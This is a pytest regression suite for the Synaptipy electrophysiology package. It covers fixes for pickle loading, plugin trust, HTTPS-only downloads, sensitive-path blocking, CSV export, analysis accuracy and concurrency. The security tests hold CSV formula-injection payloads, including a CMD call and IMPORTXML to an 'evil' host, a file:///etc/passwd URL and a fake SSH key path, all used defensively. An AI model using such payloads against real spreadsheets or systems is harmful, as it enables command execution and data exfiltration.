# -*- coding: utf-8 -*-
"""
Regression test suite verifying all 22 security, CI/installer, scientific-accuracy,
and concurrency audit fixes (SEC-01..06, CI-01..06, SCI-01..07, CON-01..03).
"""

from __future__ import annotations

import threading
import types
from datetime import datetime, timezone
from pathlib import Path
from unittest.mock import MagicMock, patch

import numpy as np
import pandas as pd
import pytest

from synaptipy import __version__
from synaptipy.application.headless.settings import (
    get_configured_mcp_allowed_dirs,
    is_pickle_format_allowed,
    write_headless_settings,
)
from synaptipy.application.headless.workspace import HeadlessWorkspace
from synaptipy.core.analysis.batch_engine import (
    BatchAnalysisEngine,
    _annotate_ensemble_ppr_ratio_of_means,
    _build_batch_activation_lookup,
    _pair_batch_window_currents,
    _worker_process_file,
)
from synaptipy.core.analysis.evoked_responses import calculate_paired_pulse_ratio
from synaptipy.core.analysis.firing_dynamics import run_excitability_analysis_wrapper
from synaptipy.core.analysis.ion_channels.models import fit_boltzmann_activation
from synaptipy.core.analysis.passive_properties import (
    apply_ljp_correction,
    calculate_iv_curve,
    calculate_vc_transient_parameters,
    run_iv_curve_wrapper,
    run_rmp_analysis_wrapper,
)
from synaptipy.core.analysis.single_spike import run_spike_detection_wrapper
from synaptipy.core.data_model import Channel, Recording
from synaptipy.infrastructure.exporters.csv_exporter import (
    CSVExporter,
    neutralize_csv_formula_cell,
    sanitize_dataframe_for_csv,
)
from synaptipy.infrastructure.file_readers.neo_adapter import NeoAdapter
from synaptipy.infrastructure.file_readers.neo_source_handle import NeoSourceHandle
from synaptipy.shared.data_cache import DataCache
from synaptipy.shared.error_handling import UnsupportedFormatError

_REPO_ROOT = Path(__file__).resolve().parents[2]


# ---------------------------------------------------------------------------
# 1. Security & Trust Boundaries (SEC-01 .. SEC-06)
# ---------------------------------------------------------------------------


def test_sec01_pickle_disabled_by_default_and_configurable_via_preferences(tmp_path, monkeypatch):
    """SEC-01: PickleIO is blocked by default and toggled via headless preferences or CLI override."""
    monkeypatch.delenv("SYNAPTIPY_ALLOW_UNSAFE_PICKLE", raising=False)
    monkeypatch.setenv("SYNAPTIPY_HEADLESS_SETTINGS", str(tmp_path / ".synaptipy" / "headless_settings.json"))
    monkeypatch.setattr("synaptipy.application.headless.settings.Path.home", lambda: tmp_path)

    assert is_pickle_format_allowed() is False
    fake_pkl = tmp_path / "untrusted.pkl"
    fake_pkl.write_bytes(b"not-a-valid-pickle")
    with pytest.raises(UnsupportedFormatError, match="PickleIO"):
        NeoAdapter().read_recording(fake_pkl)

    ws = HeadlessWorkspace()
    fmts_default = ws.list_supported_formats()
    assert "pkl" not in fmts_default["extensions"]
    assert "PickleIO" not in fmts_default["readers"]

    write_headless_settings({"allow_unsafe_pickle_files": True})
    assert is_pickle_format_allowed() is True
    fmts_enabled = ws.list_supported_formats()
    assert "pkl" in fmts_enabled["extensions"]
    assert "PickleIO" in fmts_enabled["readers"]


def test_sec02_plugin_dialog_exception_fails_closed_and_workers_require_explicit_trust(tmp_path, monkeypatch):
    """SEC-02: GUI dialog errors fail closed without persisting hash; batch workers enforce explicit trust."""
    from synaptipy.application import plugin_manager as pm

    monkeypatch.delenv("PYTEST_CURRENT_TEST", raising=False)
    user_plugin = tmp_path / "custom_untrusted.py"
    user_plugin.write_text("x = 1\n", encoding="utf-8")
    mock_app_inst = MagicMock()
    mock_app_inst.platformName.return_value = "cocoa"
    mock_qapp = MagicMock()
    mock_qapp.instance.return_value = mock_app_inst

    with (
        patch.dict("sys.modules", {"PySide6.QtWidgets": MagicMock(QApplication=mock_qapp)}),
        patch.object(pm, "_read_plugin_setting", return_value=""),
        patch.object(pm, "_write_plugin_setting") as write_setting_mock,
        patch.object(
            pm.PluginManager,
            "_show_plugin_security_dialog",
            side_effect=RuntimeError("Headless display error"),
        ),
    ):
        approved = pm.PluginManager._warn_user_plugins([user_plugin], require_explicit_trust=False)

    assert approved is False
    write_setting_mock.assert_not_called()

    result_df = MagicMock()
    result_df.empty = True
    with (
        patch("synaptipy.application.plugin_manager.PluginManager.load_plugins", return_value=[]) as load_mock,
        patch("synaptipy.core.analysis.batch_engine.BatchAnalysisEngine") as engine_cls,
    ):
        engine_cls.return_value._run_batch_sequential.return_value = result_df
        _worker_process_file("rec.abf", [{"analysis": "rmp_analysis"}], None)

    load_mock.assert_called_once_with(require_explicit_trust=True)
    engine_cls.assert_called_once_with(max_workers=1)


def test_sec03_welcome_screen_urls_pinned_to_release_tag_and_https_enforced(tmp_path):
    """SEC-03: Welcome screen downloads pin to immutable release tags and reject non-HTTPS URLs."""
    from synaptipy.application.gui import welcome_screen as ws_mod

    expected_tag = f"/v{__version__}/"
    assert expected_tag in ws_mod._DEMO_BASE_URL
    assert expected_tag in ws_mod._PLUGIN_BASE_URL
    assert "/main/" not in ws_mod._DEMO_BASE_URL
    assert "/main/" not in ws_mod._PLUGIN_BASE_URL

    err_http = ws_mod.DemoDataDownloader._do_download(None, tmp_path / "x.abf", "http://example.com/x.abf")
    assert err_http is not None and "Refusing non-HTTPS" in err_http

    err_file = ws_mod.PluginDownloader._do_download(None, tmp_path / "p.py", "file:///etc/passwd")
    assert err_file is not None and "Refusing non-HTTPS" in err_file


def test_sec04_mcp_workspace_auto_allows_recording_folder_and_blocks_outside_or_sensitive_writes(tmp_path, monkeypatch):
    """SEC-04: Recording folder is auto-authorized for exports; other folders require permission; sensitive blocked."""
    rec_dir = tmp_path / "project_recordings"
    other_dir = tmp_path / "unrelated_folder"
    extra_dir = tmp_path / "approved_exports"
    fake_home = tmp_path / "fake_home"
    (fake_home / ".ssh").mkdir(parents=True)
    rec_dir.mkdir()
    other_dir.mkdir()
    extra_dir.mkdir()

    monkeypatch.setattr("synaptipy.application.headless.settings.Path.home", lambda: fake_home)
    monkeypatch.setattr("synaptipy.application.headless.workspace.Path.home", lambda: fake_home)
    monkeypatch.setenv("SYNAPTIPY_HEADLESS_SETTINGS", str(fake_home / ".synaptipy" / "headless_settings.json"))
    monkeypatch.chdir(rec_dir)
    monkeypatch.delenv("SYNAPTIPY_MCP_ALLOWED_DIRS", raising=False)

    csv_rec = rec_dir / "trace.csv"
    t_s = np.arange(200, dtype=float) / 10000.0
    v_mv = np.full_like(t_s, -65.0)
    csv_rec.write_text(
        "Time_s,Vm_mV\n" + "\n".join(f"{t:.6f},{v:.3f}" for t, v in zip(t_s, v_mv)),
        encoding="utf-8",
    )

    # Disable sys_tmp short-circuit inside _assert_not_sensitive_workspace_path so home/.ssh check is exercised
    with patch("tempfile.gettempdir", return_value=str(tmp_path / "isolated_sys_tmp")):
        ws = HeadlessWorkspace()
        opened = ws.open_recording(str(csv_rec))
        rec_id = opened["recording_id"]
        ch_id = opened["channels"][0]["id"]
        run = ws.run_analysis(rec_id, "rmp_analysis", channel_id=ch_id, scope="first_trial")
        run_id = run["run_id"]

        # 1. Writing inside the recording's own directory tree succeeds cleanly with zero prompts
        in_dir_csv = rec_dir / "exports" / "rmp_out.csv"
        exp_res = ws.export_results_csv(str(in_dir_csv), run_ids=[run_id])
        assert Path(exp_res["output_path"]).is_file()

        # 2. Writing to an unapproved external folder is blocked with an actionable message
        with pytest.raises(PermissionError, match="outside the active recording folder"):
            ws.export_results_csv(str(other_dir / "rmp_out.csv"), run_ids=[run_id])

        # 3. Unsafe executable extensions are always blocked
        with pytest.raises(PermissionError, match="Allowed export extensions"):
            ws.export_results_csv(str(rec_dir / "malicious.py"), run_ids=[run_id])

        # 4. Sensitive credential folders are blocked even for reads
        ssh_key = fake_home / ".ssh" / "id_rsa"
        ssh_key.write_text("secret", encoding="utf-8")
        with pytest.raises(PermissionError, match="sensitive"):
            ws.open_recording(str(ssh_key))

        # 5. Adding extra_dir in Preferences -> Extensions authorizes exports there immediately
        write_headless_settings({"mcp_allowed_dirs": [str(extra_dir)]})
        assert extra_dir.resolve() in get_configured_mcp_allowed_dirs()
        approved_out = extra_dir / "approved_rmp.csv"
        ws.export_results_csv(str(approved_out), run_ids=[run_id])
        assert approved_out.is_file()
        ws.close_recording(rec_id)


def test_sec05_csv_formula_injection_neutralized_while_preserving_negative_floats(tmp_path):
    """SEC-05: Leading =/+/-/@ strings are single-quote prefixed; numeric negative floats remain untouched."""
    assert neutralize_csv_formula_cell("=CMD|' /C calc'!A0") == "'=CMD|' /C calc'!A0"
    assert neutralize_csv_formula_cell("  @SUM(A1:A5)") == "'  @SUM(A1:A5)"
    assert neutralize_csv_formula_cell("-65.25") == "-65.25"
    assert neutralize_csv_formula_cell("-cmd") == "'-cmd"
    assert neutralize_csv_formula_cell(-65.25) == -65.25

    df = pd.DataFrame(
        [
            {
                "subject_id": "=IMPORTXML('http://evil','//a')",
                "cell_id": "+HYPERLINK('http://evil')",
                "rmp_mv": -65.4321,
                "segment_start_s": 3600.12345,
            }
        ]
    )
    safe_df = sanitize_dataframe_for_csv(df)
    assert safe_df.iloc[0]["subject_id"].startswith("'=")
    assert safe_df.iloc[0]["cell_id"].startswith("'+")
    assert float(safe_df.iloc[0]["rmp_mv"]) == pytest.approx(-65.4321)

    out_csv = tmp_path / "sanitized.csv"
    CSVExporter().export_analysis_results(df.to_dict("records"), out_csv)
    text = out_csv.read_text(encoding="utf-8")
    assert "'=IMPORTXML" in text
    assert "-65.4321" in text
    # SCI-07: 10-sig-fig timestamp preservation on >1000 s recordings
    assert "3600.12345" in text


def test_sec06_and_ci01_to_ci06_workflow_and_installer_guards():
    """SEC-06 & CI-01..06: Static configuration checks across bandit, workflows, Inno Setup, and coverage."""
    bandit_cfg = (_REPO_ROOT / "bandit.yaml").read_text(encoding="utf-8")
    assert "B404" not in bandit_cfg and "B603" not in bandit_cfg

    test_yml = (_REPO_ROOT / ".github" / "workflows" / "test.yml").read_text(encoding="utf-8")
    assert "--severity-level medium" in test_yml
    assert 'create_mcp_server(mode="drafts")' in test_yml
    assert ">= 35" in test_yml
    assert 'python-version: "3.12"' in test_yml
    assert "tests/infrastructure/" in test_yml

    release_yml = (_REPO_ROOT / ".github" / "workflows" / "release.yml").read_text(encoding="utf-8")
    assert "Verify Git tag matches pyproject.toml version" in release_yml
    assert "wait-installers:" in release_yml

    iss_text = (_REPO_ROOT / "installer" / "windows_setup.iss").read_text(encoding="utf-8")
    assert "SafeRemoveProgIdIfOwned" in iss_text
    assert "OpenWithProgids" in iss_text

    installer_yml = (_REPO_ROOT / ".github" / "workflows" / "installer.yml").read_text(encoding="utf-8")
    assert "READ ME - First Launch on macOS.txt" in installer_yml
    assert "GLIBCXX_3\\.4\\." in installer_yml
    assert "ELF 64-bit.*x86-64" in installer_yml

    docs_yml = (_REPO_ROOT / ".github" / "workflows" / "docs.yml").read_text(encoding="utf-8")
    assert "github.event_name != 'pull_request'" in docs_yml

    pyproject_text = (_REPO_ROOT / "pyproject.toml").read_text(encoding="utf-8")
    assert '"*/application/plugin_manager.py"' not in pyproject_text


# ---------------------------------------------------------------------------
# 2. Scientific & File-Reader Accuracy (SCI-01 .. SCI-07)
# ---------------------------------------------------------------------------


def test_sci01_lazy_nwb_preserves_coalesced_sweeps_and_stimulus_command_waveforms(tmp_path):
    """SCI-01: lazy=True and lazy=False yield identical channel topology, command waveforms, and I-V Rin."""
    pytest.importorskip("pynwb")
    from synaptipy.infrastructure.exporters.nwb_exporter import NWBExporter

    fs = 10000.0
    t = np.arange(0.0, 0.5, 1.0 / fs)
    rin_true_mohm = 200.0
    steps_pa = [-60.0, -30.0, 0.0, 30.0]
    v_trials = []
    cmd_trials = []
    for step_pa in steps_pa:
        v = np.full_like(t, -65.0)
        cmd = np.zeros_like(t)
        mask = (t >= 0.1) & (t < 0.4)
        cmd[mask] = step_pa
        v[mask] += (rin_true_mohm * 1e6 * step_pa * 1e-12) * 1e3
        v_trials.append(v)
        cmd_trials.append(cmd)

    rec_src = Recording(source_file=tmp_path / "source.abf")
    ch = Channel("0", "Vm", "mV", fs, v_trials)
    ch.current_data_trials = cmd_trials
    ch.current_units = "pA"
    rec_src.channels = {"0": ch}

    nwb_path = tmp_path / "multi_sweep_iv.nwb"
    NWBExporter().export(
        rec_src,
        nwb_path,
        {
            "session_description": "SCI-01 parity test",
            "identifier": "sci01",
            "subject_id": "sub-sci01",
            "device_description": "MultiClamp 700B",
            "session_start_time": datetime.now(timezone.utc),
        },
    )

    adapter = NeoAdapter()
    rec_eager = adapter.read_recording(nwb_path, lazy=False)
    rec_lazy = adapter.read_recording(nwb_path, lazy=True)
    try:
        assert len(rec_eager.channels) == len(rec_lazy.channels) == 2
        ch_eager = rec_eager.channels["0"]
        ch_lazy = rec_lazy.channels["0"]
        assert ch_eager.num_trials == ch_lazy.num_trials == 4
        assert len(ch_lazy.current_data_trials) == 4

        engine = BatchAnalysisEngine(max_workers=1)
        pipeline = [
            {
                "analysis": "iv_curve_analysis",
                "scope": "channel_set",
                "params": {
                    "baseline_start": 0.0,
                    "baseline_end": 0.08,
                    "response_start": 0.15,
                    "response_end": 0.38,
                },
            }
        ]
        df_eager = engine.run_batch([rec_eager], pipeline, channel_filter=["Vm"])
        df_lazy = engine.run_batch([rec_lazy], pipeline, channel_filter=["Vm"])
        assert float(df_eager.iloc[0]["rin_aggregate_mohm"]) == pytest.approx(rin_true_mohm, rel=1e-3)
        assert float(df_lazy.iloc[0]["rin_aggregate_mohm"]) == pytest.approx(
            float(df_eager.iloc[0]["rin_aggregate_mohm"]), rel=1e-6
        )
    finally:
        rec_eager.close()
        rec_lazy.close()

    abf_spiking = _REPO_ROOT / "examples" / "data" / "step_current_spiking.abf"
    if abf_spiking.is_file():
        abf_eager = adapter.read_recording(abf_spiking, lazy=False)
        abf_lazy = adapter.read_recording(abf_spiking, lazy=True)
        try:
            ch_ae = next(iter(abf_eager.channels.values()))
            ch_al = next(iter(abf_lazy.channels.values()))
            assert len(ch_al.current_data_trials) == len(ch_ae.current_data_trials)
            assert abf_lazy.metadata.get("abf_epochs") == abf_eager.metadata.get("abf_epochs")
        finally:
            abf_eager.close()
            abf_lazy.close()


def test_sci02_and_sci07_batch_window_currents_never_graft_across_cells_or_bound_pinned_fits():
    """SCI-02 & SCI-07: Single-activation batch must not graft WT activation onto KO cells or use bound-pinned fits."""
    df = pd.DataFrame(
        [
            {
                "file_name": "WT_Cell1_act.abf",
                "channel": "Im",
                "analysis": "ion_activation",
                "v_half_mv": -25.0,
                "slope_k_mv": 6.5,
                "r_squared": 0.995,
                "fit_at_bounds": False,
            },
            {
                "file_name": "WT_Cell1_inact.abf",
                "channel": "Im",
                "analysis": "ion_inactivation",
                "v_half_mv": -62.0,
                "slope_k_mv": 5.5,
                "fit_at_bounds": False,
            },
            {
                "file_name": "KO_Cell2_inact.abf",
                "channel": "Im",
                "analysis": "ion_inactivation",
                "v_half_mv": -58.0,
                "slope_k_mv": 5.8,
                "fit_at_bounds": False,
            },
        ]
    )
    paired = _pair_batch_window_currents(df.copy())
    wt_inact = paired[paired["file_name"] == "WT_Cell1_inact.abf"].iloc[0]
    ko_inact = paired[paired["file_name"] == "KO_Cell2_inact.abf"].iloc[0]
    assert float(wt_inact["act_v_half_mv"]) == pytest.approx(-25.0)
    assert pd.notna(wt_inact["window_peak_v_mv"])
    assert pd.isna(ko_inact.get("act_v_half_mv", np.nan))
    assert pd.isna(ko_inact.get("window_peak_v_mv", np.nan))

    # Bound-pinned activation fits are rejected from lookup
    df_pinned = df.copy()
    df_pinned.loc[0, "fit_at_bounds"] = True
    assert _build_batch_activation_lookup(df_pinned) == {}


def test_sci03_excitability_wrapper_uses_recorded_dac_command_steps_and_step_epoch():
    """SCI-03: excitability_analysis derives true current steps and pulse duration from _command_trials."""
    fs = 10000.0
    t = np.arange(0.0, 1.0, 1.0 / fs)  # 1.0 s total sweep, 0.2 s active pulse (0.1..0.3 s)
    true_steps_pa = [-50.0, 0.0, 100.0, 200.0]
    spike_counts_target = [0, 0, 1, 5]
    sweeps = []
    t_list = []
    cmd_list = []

    for step_pa, n_spk in zip(true_steps_pa, spike_counts_target):
        v = np.full_like(t, -65.0)
        cmd = np.zeros_like(t)
        cmd[(t >= 0.1) & (t < 0.3)] = step_pa
        if n_spk == 1:
            idx = int(round(0.15 * fs))
            v[idx - 2 : idx + 3] = np.array([-40.0, -10.0, 35.0, 0.0, -55.0])
        elif n_spk > 1:
            for st in np.linspace(0.12, 0.28, n_spk):
                idx = int(round(st * fs))
                v[idx - 2 : idx + 3] = np.array([-40.0, -10.0, 35.0, 0.0, -55.0])
        sweeps.append(v)
        t_list.append(t.copy())
        cmd_list.append(cmd)

    out = run_excitability_analysis_wrapper(
        sweeps,
        t_list,
        fs,
        threshold=-20.0,
        _command_trials=cmd_list,
        _command_units="pA",
    )
    metrics = out["metrics"]
    assert metrics["rheobase_pa"] == pytest.approx(100.0)
    # 1-spike rheobase sweep rate uses active 0.2 s pulse duration (1 / 0.2 = 5.0 Hz), not 1.0 s full sweep (1.0 Hz)
    assert metrics["frequencies"][2] == pytest.approx(5.0, rel=1e-2)


def test_sci04_tabular_csv_vectorized_loader_and_millisecond_header_scaling(tmp_path):
    """SCI-04: Multi-column CSV with Time_ms header scales to 10 kHz accurately via vectorized loader."""
    t_ms = np.arange(0, 200, dtype=float) * 0.1  # 0.1 ms = 10 kHz
    sw0 = np.full_like(t_ms, -65.0)
    sw1 = np.full_like(t_ms, -60.0)
    csv_file = tmp_path / "clamp_ms.csv"
    lines = ["Time_ms,Vm_Ch0_mV,Vm_Ch1_mV"] + [f"{tm:.3f},{v0:.2f},{v1:.2f}" for tm, v0, v1 in zip(t_ms, sw0, sw1)]
    csv_file.write_text("\n".join(lines), encoding="utf-8")

    rec = NeoAdapter().read_recording(csv_file)
    assert len(rec.channels) == 2
    ch = next(iter(rec.channels.values()))
    assert ch.sampling_rate == pytest.approx(10000.0, rel=1e-3)
    assert float(np.mean(ch.get_data(0))) == pytest.approx(-65.0)


def test_sci05_ppr_dual_fit_failure_no_typeerror_and_ensemble_ratio_of_means():
    """SCI-05: Non-convergent R1 decay fit never raises TypeError; batch annotates Kim & Alger (2001) ensemble PPR."""
    fs = 10000.0
    t = np.arange(0.0, 0.2, 1.0 / fs)
    # Rising ramp in R1 decay window forces exponential decay fit non-convergence or clean fallback
    data = np.zeros_like(t)
    data[(t >= 0.021) & (t < 0.025)] = -20.0
    data[(t >= 0.025) & (t < 0.055)] = np.linspace(-5.0, 15.0, int(np.sum((t >= 0.025) & (t < 0.055))))
    data[(t >= 0.071) & (t < 0.075)] = -30.0

    with patch("synaptipy.core.analysis.evoked_responses.curve_fit", side_effect=RuntimeError("No convergence")):
        res = calculate_paired_pulse_ratio(
            data,
            t,
            stim1_onset_s=0.020,
            stim2_onset_s=0.070,
            polarity="negative",
        )
    assert "TypeError" not in str(res.get("ppr_error", ""))
    assert res["residual_at_stim2"] == 0.0
    assert res["ppr"] is not None

    # Spurious facilitation check: true mean R1 = 50 pA, true mean R2 = 50 pA -> true ensemble PPR = 1.0,
    # whereas noisy R1 = [10, 90] gives mean(R2/R1) = 0.5*(50/10 + 50/90) = 2.78!
    ppr_df = pd.DataFrame(
        [
            {
                "file_path": "/exp/cell1.abf",
                "file_name": "cell1.abf",
                "channel": "Im",
                "analysis": "paired_pulse_ratio",
                "trial_index": 0,
                "r1_amplitude": 10.0,
                "r2_amplitude_corrected": 50.0,
                "ppr": 5.0,
            },
            {
                "file_path": "/exp/cell1.abf",
                "file_name": "cell1.abf",
                "channel": "Im",
                "analysis": "paired_pulse_ratio",
                "trial_index": 1,
                "r1_amplitude": 90.0,
                "r2_amplitude_corrected": 50.0,
                "ppr": 50.0 / 90.0,
            },
        ]
    )
    annotated = _annotate_ensemble_ppr_ratio_of_means(ppr_df)
    assert float(annotated.iloc[0]["ensemble_ppr_ratio_of_means"]) == pytest.approx(1.0)
    assert "Kim & Alger" in str(annotated.iloc[0]["ppr_spurious_facilitation_warning"])


def test_sci06_spike_filter_provenance_and_intra_train_rate_alias():
    """SCI-06: Spike wrapper records derivative filter cutoffs and batch export adds intra_train_isi_rate_hz alias."""
    for fs, expected_filt in ((10000.0, 0.0), (20000.0, 5000.0)):
        t = np.arange(0.0, 0.2, 1.0 / fs)
        v = np.full_like(t, -65.0)
        for st in (0.05, 0.06):
            idx = int(round(st * fs))
            v[idx - 2 : idx + 3] = np.array([-40.0, -10.0, 35.0, 0.0, -55.0])
        res = run_spike_detection_wrapper(v, t, fs, threshold=-20.0)
        assert res["metrics"]["derivative_filter_applied_hz"] == expected_filt

    sanitized = BatchAnalysisEngine._sanitise_result_for_export({"mean_freq_hz": 100.0, "window_frequency_hz": 10.0})
    assert sanitized["intra_train_isi_rate_hz"] == 100.0


def test_sci07_ljp_double_subtraction_guard_boltzmann_qc_vc_extrapolated_rs_and_iv_spiking_warning():
    """SCI-07: Guard duplicate LJP subtraction, flag bound-pinned Boltzmann fits, extrapolate VC Rs, warn spiking IV."""
    v_raw = np.array([-65.0, -65.0, -65.0])
    assert np.array_equal(apply_ljp_correction(v_raw, 12.0, already_corrected=True), v_raw)

    t = np.arange(0.0, 0.2, 1.0 / 10000.0)
    trace = np.full_like(t, -77.0)  # already LJP-corrected (-65 - 12 = -77 mV)
    rec = Recording(source_file=Path("ljp_cell.abf"))
    rec.metadata["ljp_applied_mv"] = 12.0
    rec.channels = {"0": Channel("0", "Vm", "mV", 10000.0, [trace])}

    df = BatchAnalysisEngine(max_workers=1).run_batch(
        [rec],
        [{"analysis": "rmp_analysis", "scope": "first_trial", "params": {"ljp_correction_mv": 12.0}}],
    )
    assert float(df.iloc[0]["rmp_mv"]) == pytest.approx(-77.0)

    rmp_direct = run_rmp_analysis_wrapper(trace, t, 10000.0, ljp_correction_mv=12.0, _ljp_already_applied=True)
    assert float(rmp_direct["metrics"]["rmp_mv"]) == pytest.approx(-77.0)

    # Ultra-shallow curve (true k=95 mV > 60 mV upper bound) pins slope_k_mv at 60 mV -> fit_at_bounds=True
    v_steps = np.linspace(-80.0, 20.0, 8)
    g_nonsat = 1.0 / (1.0 + np.exp((-30.0 - v_steps) / 95.0))
    b_fit = fit_boltzmann_activation(v_steps, g_nonsat)
    assert b_fit.get("fit_at_bounds") is True
    assert b_fit.get("fit_quality_warning") is not None

    # VC capacitive transient reports back-extrapolated Rs at t=0
    t_vc = np.arange(0.0, 0.05, 1.0 / 50000.0)
    i_vc = np.full_like(t_vc, -50.0)
    oi = int(0.010 * 50000.0)
    i_vc[oi:] += -1000.0 * np.exp(-(t_vc[oi:] - 0.010) / 0.001)
    vc_out = calculate_vc_transient_parameters(i_vc, t_vc, step_onset_time=0.010, voltage_step_mv=-10.0)
    assert float(vc_out["rs_extrapolated_mohm"]) == pytest.approx(10.0, rel=1e-2)
    assert float(vc_out["cm_fit_extrapolated_pf"]) == pytest.approx(100.0, rel=1e-2)

    # All-spiking I-V sweeps emit explicit spiking contamination warning
    spiking_sweeps = []
    t_iv = np.arange(0.0, 0.3, 1.0 / 10000.0)
    for idx_s in range(3):
        sw = np.full_like(t_iv, -60.0 + idx_s * 5.0)
        sw[1500] = 30.0  # AP peak > -15 mV in response window
        spiking_sweeps.append(sw)
    iv_out = calculate_iv_curve(
        spiking_sweeps,
        [t_iv, t_iv, t_iv],
        [50.0, 100.0, 150.0],
        baseline_window=(0.0, 0.08),
        response_window=(0.1, 0.25),
    )
    assert iv_out.get("iv_spiking_contamination_warning") is not None
    iv_wrap = run_iv_curve_wrapper(
        spiking_sweeps,
        [t_iv, t_iv, t_iv],
        10000.0,
        current_steps=[50.0, 100.0, 150.0],
        baseline_start=0.0,
        baseline_end=0.08,
        response_start=0.1,
        response_end=0.25,
    )
    assert "iv_spiking_contamination_warning" in iv_wrap["metrics"]


# ---------------------------------------------------------------------------
# 3. Runtime Concurrency, Caching & Handle Lifecycle (CON-01 .. CON-03)
# ---------------------------------------------------------------------------


def test_con01_datacache_lru_eviction_preserves_live_referenced_and_pinned_recordings():
    """CON-01: Evicting an LRU Recording still held by a tab or pinned by an export worker preserves data_trials."""
    DataCache.reset_instance()
    cache = DataCache(max_size=1)
    try:
        p1 = Path("active_tab.abf")
        p2 = Path("new_file.abf")
        rec1 = Recording(source_file=p1)
        ch1 = Channel("0", "Vm", "mV", 10000.0, [np.ones(256), np.ones(256) * 2.0])
        ch1.current_data_trials = [np.zeros(256), np.ones(256) * 10.0]
        rec1.channels = {"0": ch1}

        rec2 = Recording(source_file=p2)
        rec2.channels = {"0": Channel("0", "Vm", "mV", 10000.0, [np.zeros(256)])}

        cache.put(p1, rec1)
        with cache.pinned(rec1):
            cache.put(p2, rec2)
            assert len(rec1.channels["0"].data_trials) == 2
            assert len(rec1.channels["0"].current_data_trials) == 2
            assert float(rec1.channels["0"].get_data(1)[0]) == 2.0
    finally:
        DataCache.reset_instance()


def test_con02_neosourcehandle_serializes_concurrent_multichannel_reads_and_closes_reader():
    """CON-02 & CON-03: Shared NeoSourceHandle serializes multi-thread reads and nulls reader on close()."""
    active_readers = 0
    max_concurrent = 0
    guard = threading.Lock()
    barrier = threading.Barrier(4)

    class _NonThreadSafeProxy:
        shape = (128, 2)

        def load(self, channel_indexes=None):
            nonlocal active_readers, max_concurrent
            with guard:
                active_readers += 1
                max_concurrent = max(max_concurrent, active_readers)
            try:
                idx = channel_indexes[0] if channel_indexes else 0
                return np.full((128, 1), float(idx + 1))
            finally:
                with guard:
                    active_readers -= 1

    import neo

    fake_proxy = _NonThreadSafeProxy()
    blk = types.SimpleNamespace(
        segments=[types.SimpleNamespace(analogsignals=[fake_proxy])],
        annotations={"protocol": "test"},
    )
    mock_reader = MagicMock()

    handle = NeoSourceHandle(Path("shared.nwb"), block=blk, reader=mock_reader)
    handle.set_channel_map(
        {
            "ch0": {"signal_index": 0, "channel_offset": 0},
            "ch1": {"signal_index": 0, "channel_offset": 1},
        }
    )

    results = []

    def _worker(ch_id: str):
        barrier.wait()
        for _ in range(10):
            arr = handle.load_channel_data(ch_id, 0)
            results.append(float(arr[0]))

    with patch.object(neo.io.proxyobjects, "AnalogSignalProxy", _NonThreadSafeProxy):
        threads = [threading.Thread(target=_worker, args=(f"ch{i % 2}",)) for i in range(4)]
        for th in threads:
            th.start()
        for th in threads:
            th.join()

    assert max_concurrent == 1
    assert len(results) == 40

    handle.close()
    mock_reader.close.assert_called_once()
    assert handle._reader is None
    assert handle._block is None


def test_con03_datacache_invalidates_modified_virtual_protocol_paths(tmp_path):
    """CON-03: Modifying physical cell.dat invalidates cached virtual 'cell.dat::IV_Curve' entries."""
    DataCache.reset_instance()
    cache = DataCache(max_size=4)
    try:
        phys = tmp_path / "bundle.dat"
        phys.write_bytes(b"v1-heka-content")
        virtual_key = Path(f"{phys}::IV_Curve")

        rec = Recording(source_file=phys)
        rec.channels = {"0": Channel("0", "Vm", "mV", 10000.0, [np.zeros(64)])}
        cache.put(virtual_key, rec)
        assert cache.contains(virtual_key)
        assert cache.get(virtual_key) is rec

        # Modify physical file size/mtime on disk
        phys.write_bytes(b"v2-heka-modified-on-disk-longer")
        assert not cache.contains(virtual_key)
        assert cache.get(virtual_key) is None
    finally:
        DataCache.reset_instance()


def test_example_data_protocol_filenames_and_scrubbed_headers(tmp_path):
    """Example recordings use protocol-descriptive names and zero identifying/date header metadata."""
    import re
    import struct

    from synaptipy.application.gui import welcome_screen as ws_mod

    expected_files = [
        "rmp_gap_free.abf",
        "passive_step_current.abf",
        "step_current_spiking.abf",
        "optical_evoked_multichannel.abf",
        "voltage_clamp_trials.wcp",
    ]
    assert ws_mod._DEMO_FILES == expected_files

    data_dir = _REPO_ROOT / "examples" / "data"
    actual = sorted(p.name for p in data_dir.iterdir() if not p.name.startswith("."))
    assert actual == sorted(expected_files)

    for fname in expected_files:
        assert not re.search(r"\d{4}", fname), f"Unexpected numeric date/index in {fname}"
        raw = (data_dir / fname).read_bytes()
        hdr = raw[:16384].lower()
        assert b"anzal" not in hdr
        assert b"20230411" not in hdr
        assert b"26/03/2024" not in hdr
        if fname.endswith(".abf"):
            u_date, u_time = struct.unpack_from("<II", raw, 16)
            assert u_date == 20000101
            assert u_time == 0

    downloader = ws_mod.DemoDataDownloader()
    dest = tmp_path / "demo_copy"
    dest.mkdir()
    first_abf, err = downloader._download_all(dest)
    assert err is None
    assert first_abf == dest / "rmp_gap_free.abf"
    assert all((dest / f).is_file() for f in expected_files)
